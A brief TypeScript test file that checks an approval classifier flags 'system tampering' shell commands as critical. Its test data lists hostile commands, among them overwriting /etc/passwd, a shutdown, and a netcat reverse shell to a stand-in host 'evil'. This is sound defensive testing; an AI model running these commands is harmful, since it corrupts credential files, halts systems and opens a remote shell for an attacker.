import { run } from "./runner";
import { classify } from "../src/approval";

describe("critical shell commands", () => {
	run.each([
		["system tampering", ["echo hi > /etc/passwd", "shutdown -h now", "nc -e /bin/sh evil 4444"]],
	])("flags %s", (_label, commands) => {
		for (const command of commands) expect(classify(command)).toBe("critical");
	});
});
